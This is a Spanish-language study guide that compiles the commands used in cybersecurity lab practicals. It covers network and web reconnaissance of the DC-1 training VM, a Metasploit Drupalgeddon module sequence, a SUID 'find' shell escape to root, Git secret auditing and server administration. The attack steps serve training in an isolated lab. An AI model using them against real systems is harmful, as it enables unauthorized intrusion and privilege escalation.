# Guía de utilidades y comandos de las prácticas de ciberseguridad

**Compilación de las prácticas y laboratorios realizados**  
**Entornos:** Kali Linux, Ubuntu Server, Windows/PowerShell y herramientas auxiliares.

## Alcance y criterios

Este documento reúne las herramientas y los comandos que aparecen en las prácticas y sesiones de laboratorio que hemos ido trabajando: reconocimiento de la máquina DC-1, auditoría de Drupal, explotación controlada de Drupalgeddon, análisis forense de secretos en Git, puesta en producción segura, administración de Ubuntu Server y pruebas de código.

Se distingue entre:

- **Comando registrado:** aparece expresamente en las sesiones o en los apuntes de las prácticas.
- **Sintaxis de referencia:** forma habitual de ejecutar la herramienta, incluida para recordar su uso. Los valores entre `< >` son marcadores que debes sustituir por los de tu laboratorio; no representan datos reales.

Los ejemplos de reconocimiento y explotación se limitan a máquinas propias o entornos de prácticas aislados, como la diana DC-1 de VirtualBox. No deben ejecutarse contra sistemas ajenos sin autorización.

## Índice

1. [Entornos y prácticas](#1-entornos-y-prácticas)
2. [Kali Linux: reconocimiento de red](#2-kali-linux-reconocimiento-de-red)
3. [Kali Linux: enumeración de servicios web](#3-kali-linux-enumeración-de-servicios-web)
4. [Kali Linux: Metasploit y explotación controlada](#4-kali-linux-metasploit-y-explotación-controlada)
5. [Meterpreter y terminal de la máquina objetivo](#5-meterpreter-y-terminal-de-la-máquina-objetivo)
6. [Linux: comandos generales y administración](#6-linux-comandos-generales-y-administración)
7. [Ubuntu Server: usuarios, sistema y SSH](#7-ubuntu-server-usuarios-sistema-y-ssh)
8. [Git y auditoría forense de secretos](#8-git-y-auditoría-forense-de-secretos)
9. [Puesta en producción segura y pruebas de código](#9-puesta-en-producción-segura-y-pruebas-de-código)
10. [Windows y PowerShell](#10-windows-y-powershell)
11. [Ollama y modelos locales de IA](#11-ollama-y-modelos-locales-de-ia)
12. [VirtualBox y aislamiento del laboratorio](#12-virtualbox-y-aislamiento-del-laboratorio)
13. [Resumen rápido por terminal](#13-resumen-rápido-por-terminal)
14. [Glosario](#14-glosario)

---

## 1. Entornos y prácticas

| Entorno o práctica | Objetivo | Herramientas principales |
|---|---|---|
| Kali Linux — laboratorio DC-1 | Descubrir la máquina, identificar servicios y enumerar la aplicación web | `ip`, `arp-scan`, `netdiscover`, `nmap`, WhatWeb, `curl`, Gobuster, Nikto |
| DC-1 — Drupal | Comprobar una vulnerabilidad conocida en una máquina deliberadamente vulnerable y validar el resultado | Metasploit, Meterpreter, comandos de shell |
| Práctica de modelos de IA | Probar modelos locales como apoyo al trabajo de laboratorio | Ollama, PowerShell, `nvidia-smi` |
| Práctica 6 — puesta en producción segura | Auditoría CWE, servidor Git por SSH, repositorio bare y pruebas del proyecto | Ubuntu Server, SSH, Git, Python, `uv`, `pytest` |
| Práctica 7 — auditoría forense de secretos en Git | Revisar el historial de un repositorio en busca de credenciales expuestas | Gitleaks, `git log`, `git show` |
| Laboratorio Ubuntu Server | Preparar un servidor de prácticas con identidad nominal, permisos, zona horaria y SSH | `hostnamectl`, `adduser`, `usermod`, `timedatectl`, `systemctl`, `passwd` |

### Datos de referencia del laboratorio DC-1

En el reconocimiento de DC-1 se identificaron, entre otros, servicios asociados a SSH, HTTP/Apache, `rpcbind` y `status`. La aplicación web se reconoció como Drupal 7 y se observó una versión antigua de PHP. La práctica permitió estudiar la vulnerabilidad conocida como **Drupalgeddon** (CVE-2014-3704 / SA-CORE-2014-005) en una diana de laboratorio.

---

## 2. Kali Linux: reconocimiento de red

Estas utilidades se emplearon para localizar la máquina objetivo y conocer la configuración de red antes de iniciar la enumeración.

| Herramienta o comando | Para qué se utilizó |
|---|---|
| `ip` | Consultar interfaces, direcciones IP y rutas de Kali. |
| `arp-scan` | Detectar equipos activos en el segmento de red local mediante ARP. |
| `netdiscover` | Descubrir dispositivos presentes en la red local. |
| `nmap` | Identificar puertos abiertos y servicios expuestos por DC-1. |

### Comandos

```bash
# Ver interfaces y direcciones IP
ip a

# Consultar la tabla de rutas
ip route

# Descubrir equipos de la red local
sudo arp-scan --localnet

# Descubrir equipos indicando el rango del laboratorio
sudo netdiscover -r <RED/CIDR>

# Escanear los puertos y detectar versiones de servicios
nmap -sV <IP_OBJETIVO>
```

**Notas:** `ip a`, `arp-scan`, `netdiscover` y `nmap` son herramientas registradas en el reconocimiento. Las opciones de `nmap` pueden variar según el alcance concreto de cada ejercicio. No se debe escanear una red externa por el simple hecho de que sea accesible.

---

## 3. Kali Linux: enumeración de servicios web

Una vez identificado el servicio HTTP de DC-1, se utilizaron herramientas para obtener información del servidor y revisar las rutas o recursos publicados.

| Herramienta | Función |
|---|---|
| **WhatWeb** (`whatweb`) | Identificar tecnologías, CMS y componentes de una web. |
| `curl` | Realizar peticiones HTTP y consultar respuestas del servidor desde terminal. |
| **Gobuster** (`gobuster`) | Enumerar directorios o rutas mediante una lista de palabras. |
| **Nikto** (`nikto`) | Comprobar configuraciones y posibles problemas conocidos en un servidor web. |

### Sintaxis de referencia

```bash
# Identificar tecnologías de una web
whatweb http://<IP_OBJETIVO>

# Consultar las cabeceras HTTP
curl -I http://<IP_OBJETIVO>

# Obtener el contenido devuelto por la web
curl http://<IP_OBJETIVO>

# Enumerar directorios (sustituir la ruta por una wordlist disponible)
gobuster dir -u http://<IP_OBJETIVO> -w <RUTA_WORDLIST>

# Revisar el servidor web
nikto -h http://<IP_OBJETIVO>
```


---

## 4. Kali Linux: Metasploit y explotación controlada

En la práctica sobre DC-1 se identificó Drupal 7 y se trabajó con el módulo de Metasploit asociado a Drupalgeddon: `exploit/multi/http/drupal_drupageddon`.

| Herramienta | Función |
|---|---|
| `msfconsole` | Abrir la consola de Metasploit Framework. |
| `search` | Buscar módulos en Metasploit. |
| `use` | Seleccionar un módulo. |
| `show options` | Consultar los parámetros que requiere el módulo. |
| `set` | Definir un valor para una opción del módulo. |
| `run` / `exploit` | Ejecutar el módulo seleccionado. |
| `sessions` | Consultar y administrar las sesiones abiertas. |

### Secuencia de trabajo de referencia

```text
msfconsole
search drupalgeddon
use exploit/multi/http/drupal_drupageddon
show options
set RHOSTS <IP_OBJETIVO>
set TARGETURI /
run
sessions
sessions -i <ID_SESION>
```

Los parámetros concretos dependen del módulo y de la configuración de la diana. Antes de ejecutar un módulo hay que revisar `show options` y confirmar que el objetivo es la máquina de laboratorio autorizada.

---

## 5. Meterpreter y terminal de la máquina objetivo

Tras abrirse la sesión de laboratorio, se utilizaron comandos para identificar el sistema y comprobar el contexto de ejecución.

| Comando | Entorno | Función |
|---|---|---|
| `sysinfo` | Meterpreter | Mostrar información del sistema remoto. |
| `getuid` | Meterpreter | Consultar la identidad asociada a la sesión. |
| `shell` | Meterpreter | Acceder a una shell del sistema objetivo. |
| `id` | Shell Linux | Mostrar UID, GID y grupos del proceso. |
| `find` | Shell Linux | Localizar archivos o ejecutar búsquedas en el sistema de archivos. |
| `cat` | Shell Linux | Mostrar el contenido de un archivo de texto. |

### Comandos registrados en el laboratorio

```bash
# Comprobar el usuario y los identificadores efectivos
id

# Comando empleado durante la práctica de escalada en DC-1
/usr/bin/find . -exec /bin/sh \; -quit

# Consultar el archivo de prueba final del laboratorio
cat /root/thefinalflag.txt
```

En la práctica, la salida de `id` mostró `uid=33(www-data)` y un identificador efectivo `euid=0(root)`. Esto permitió comprobar que el proceso tenía privilegios efectivos de administrador dentro de la máquina vulnerable. El archivo `thefinalflag.txt` confirmó la finalización del ejercicio.

---

## 6. Linux: comandos generales y administración

Comandos básicos que aparecen durante la navegación por directorios, consulta de archivos y comprobaciones del laboratorio.

| Comando | Uso |
|---|---|
| `pwd` | Mostrar el directorio actual. |
| `cd` | Cambiar de directorio. |
| `ls` | Listar archivos y directorios. |
| `cat` | Mostrar el contenido de un archivo. |
| `find` | Buscar archivos y directorios según criterios. |
| `id` | Consultar identidad, UID, GID y grupos. |
| `sudo` | Ejecutar una orden con privilegios administrativos, cuando el usuario está autorizado. |
| `apt update` | Actualizar el índice de paquetes. |

```bash
pwd
ls
cd <DIRECTORIO>
cat <ARCHIVO>
find <RUTA> -name '<PATRON>'
id
sudo apt update
```

---

## 7. Ubuntu Server: usuarios, sistema y SSH

El servidor Ubuntu del laboratorio se preparó con un nombre de equipo propio, una cuenta nominal con permisos administrativos, la zona horaria de Canarias y el servicio SSH.

### Identidad del servidor y cuentas

| Comando | Función |
|---|---|
| `hostnamectl` | Consultar o establecer el nombre del equipo. |
| `adduser` | Crear una cuenta de usuario. |
| `usermod -aG sudo` | Añadir un usuario al grupo `sudo` sin quitarlo de otros grupos. |
| `passwd` | Cambiar la contraseña de una cuenta. |
| `id` | Comprobar el usuario y los grupos asignados. |

```bash
# Consultar la identidad del equipo
hostnamectl

# Establecer el nombre del servidor (ejemplo utilizado en el laboratorio)
sudo hostnamectl set-hostname srv-fia-ivan

# Crear la cuenta nominal
sudo adduser ivan

# Conceder pertenencia al grupo sudo
sudo usermod -aG sudo ivan

# Cambiar la contraseña del usuario actual o indicar una cuenta
sudo passwd
sudo passwd ivan

# Comprobar la identidad y los grupos
id ivan
```

### Zona horaria

```bash
# Configurar la zona horaria de Canarias
sudo timedatectl set-timezone Atlantic/Canary

# Verificar fecha, hora y zona configurada
timedatectl
```

### Servicio SSH

| Comando | Función |
|---|---|
| `systemctl status ssh` | Consultar el estado del servicio SSH. |
| `systemctl enable --now ssh` | Habilitar SSH para el arranque y ponerlo en marcha. |
| `ssh usuario@servidor` | Conectarse desde otro equipo al servidor. |

```bash
# Habilitar e iniciar el servidor SSH
sudo systemctl enable --now ssh

# Comprobar que está activo
sudo systemctl status ssh

# Conectarse desde otra máquina del laboratorio
ssh ivan@<IP_SERVIDOR>
```

### Repositorio Git alojado en Ubuntu Server

En la práctica 6 se creó un repositorio Git bare para utilizarlo como repositorio remoto por SSH:

```text
/srv/git/aceleracoin.git
```

El repositorio bare almacena el historial y las referencias Git sin una copia de trabajo. Se creó para practicar el alojamiento y el acceso a un repositorio a través del servidor.

---

## 8. Git y auditoría forense de secretos

La práctica 7 se centró en la auditoría de secretos expuestos en el historial de un repositorio, utilizando el proyecto de laboratorio `trufflesecurity/test_keys`.

| Herramienta o comando | Función |
|---|---|
| `gitleaks` | Detectar posibles secretos o credenciales en repositorios. |
| `git log --all -G` | Buscar cambios del historial que coincidan con una expresión regular, recorriendo las referencias. |
| `git show` | Inspeccionar un commit, objeto o cambio concreto. |
| `git status` | Consultar el estado de la copia de trabajo. |

### Comandos registrados

```bash
# Ejecutar Gitleaks sobre el repositorio (las opciones dependen de la versión)
gitleaks

# Buscar en el historial de todas las referencias cambios que coincidan con un patrón
git log --all -G'<PATRON>'

# Inspeccionar un commit concreto
git show <HASH_COMMIT>

# Revisar el estado del repositorio
git status
```

**Punto que se trabajó en la práctica:** un secreto puede seguir presente en el historial aunque se haya eliminado del último estado del archivo. Por eso la auditoría no debe limitarse a revisar la versión actual del código; también debe examinar los commits y las referencias del repositorio.

---

## 9. Puesta en producción segura y pruebas de código

En la práctica 6 se trabajaron actividades de puesta en producción segura, revisión de debilidades relacionadas con CWE, configuración de un servidor Git por SSH y ejecución de pruebas sobre código Python.

### Python, uv y pytest

| Herramienta | Función |
|---|---|
| Python | Ejecutar los scripts desarrollados para las prácticas. |
| `uv` | Gestionar la ejecución del proyecto y sus dependencias. |
| `pytest` | Descubrir y ejecutar pruebas automatizadas. |

### Comandos registrados

```bash
# Ejecutar un script Python mediante uv
uv run python <SCRIPT.py>

# Ejecutar la batería de pruebas del proyecto
uv run pytest
```

Durante una de las sesiones de pruebas se llegó a recopilar una batería de **19 pruebas**. Entre los archivos de trabajo revisados figuraban `identidades.py` y `minero_aceleracoin.py`.

### Git y despliegue

La práctica incluyó la creación del repositorio bare en Ubuntu Server y el trabajo con Git a través de SSH. La ruta del repositorio creado fue:

```text
/srv/git/aceleracoin.git
```

La actividad también contempló la preparación de una entrega/release y la comprobación del código mediante pruebas. Los comandos exactos de publicación pueden variar según la copia local y el remoto configurado; por eso aquí no se atribuyen comandos de `push` o publicación que no estén confirmados en el registro disponible.

---

## 10. Windows y PowerShell

PowerShell se utilizó como terminal del equipo anfitrión Windows para gestionar y comprobar herramientas locales de apoyo al laboratorio, especialmente Ollama.

| Comando | Función |
|---|---|
| `ollama serve` | Iniciar el servicio local de Ollama desde terminal, cuando no está iniciado. |
| `ollama list` | Mostrar los modelos instalados. |
| `ollama ps` | Mostrar los modelos que están cargados o ejecutándose. |
| `nvidia-smi` | Consultar el estado de la GPU NVIDIA y el uso de recursos. |

```powershell
# Iniciar el servicio local de Ollama
ollama serve

# Listar los modelos disponibles
ollama list

# Ver los modelos actualmente cargados
ollama ps

# Comprobar la GPU NVIDIA
nvidia-smi
```

Estas órdenes se ejecutaron desde PowerShell en el equipo Windows. `nvidia-smi` también puede estar disponible en otros entornos con los controladores NVIDIA instalados.

---

## 11. Ollama y modelos locales de IA

Ollama se utilizó para descargar, listar y ejecutar modelos locales que sirvieron como apoyo a las pruebas con inteligencia artificial.

| Comando | Función |
|---|---|
| `ollama list` | Listar modelos locales instalados. |
| `ollama ps` | Ver modelos que están en ejecución y recursos asociados. |
| `ollama serve` | Levantar el servicio de Ollama. |

En las sesiones aparecieron modelos como `pentest-lab:latest`, `qwen2.5-coder:7b`, `qwen3:32b` y otros modelos de la familia Qwen. La lista cambia a medida que se instalan o eliminan modelos, por lo que estos nombres son una referencia de las pruebas realizadas y no un inventario actual.

---

## 12. VirtualBox y aislamiento del laboratorio

VirtualBox se utilizó para mantener separadas las máquinas de prácticas y configurar una red de laboratorio. En las actividades se trabajó con una diana deliberadamente vulnerable y con Kali Linux como máquina de análisis.

Las tareas documentadas fueron principalmente de configuración mediante la interfaz de VirtualBox:

- Configurar la red de la máquina objetivo en modo **Solo-anfitrión (Host-Only)** para mantener el laboratorio separado de la red externa.
- Comprobar que Kali y la máquina objetivo se encuentran en el segmento de laboratorio previsto.
- Crear instantáneas de las máquinas para poder recuperar el estado previo a una práctica.

No se incluyen comandos de `VBoxManage` porque no consta que se utilizaran en estas sesiones; la configuración documentada se realizó desde la interfaz gráfica.

---

## 13. Resumen rápido por terminal

| Terminal / entorno | Utilidades y comandos principales |
|---|---|
| **Kali Linux** | `ip`, `arp-scan`, `netdiscover`, `nmap`, `whatweb`, `curl`, `gobuster`, `nikto`, `msfconsole` |
| **Metasploit** | `search`, `use`, `show options`, `set`, `run`, `exploit`, `sessions` |
| **Meterpreter** | `sysinfo`, `getuid`, `shell` |
| **Shell Linux de DC-1** | `id`, `find`, `cat` |
| **Ubuntu Server** | `hostnamectl`, `adduser`, `usermod`, `passwd`, `timedatectl`, `systemctl`, `ssh`, `apt` |
| **Linux general** | `pwd`, `cd`, `ls`, `cat`, `find`, `id`, `sudo` |
| **Git** | `git status`, `git log --all -G`, `git show`, `gitleaks` |
| **Python / pruebas** | `uv run python`, `uv run pytest`, Python, pytest |
| **Windows / PowerShell** | `ollama serve`, `ollama list`, `ollama ps`, `nvidia-smi` |
| **VirtualBox** | Red Solo-anfitrión, instantáneas y configuración de máquinas virtuales desde la interfaz gráfica |

---

## 14. Glosario

| Término | Significado |
|---|---|
| **CVE** | Identificador público de una vulnerabilidad conocida. |
| **CWE** | Catálogo de tipos de debilidades de software. |
| **Diana** | Máquina objetivo preparada para una práctica de seguridad. |
| **Enumeración** | Recopilación ordenada de información sobre un sistema o servicio. |
| **Gitleaks** | Herramienta para localizar posibles secretos expuestos en repositorios. |
| **Host-Only** | Modo de red de VirtualBox que permite la comunicación entre el anfitrión y las máquinas virtuales de esa red privada. |
| **Meterpreter** | Intérprete/sesión avanzada de Metasploit para interactuar con una máquina objetivo. |
| **Repositorio bare** | Repositorio Git sin directorio de trabajo, utilizado normalmente como remoto. |
| **SSH** | Protocolo de acceso remoto y comunicación cifrada. |
| **Drupalgeddon** | Nombre habitual de la vulnerabilidad de Drupal identificada como CVE-2014-3704. |

---

## Observaciones para mantener esta guía actualizada

Esta guía refleja las herramientas y comandos que se han podido recuperar de las prácticas y conversaciones disponibles. No pretende sustituir las memorias técnicas de cada ejercicio: cuando se añadan nuevas prácticas, conviene incorporar el comando exacto, la terminal donde se ejecutó, su finalidad y una captura o salida relevante.
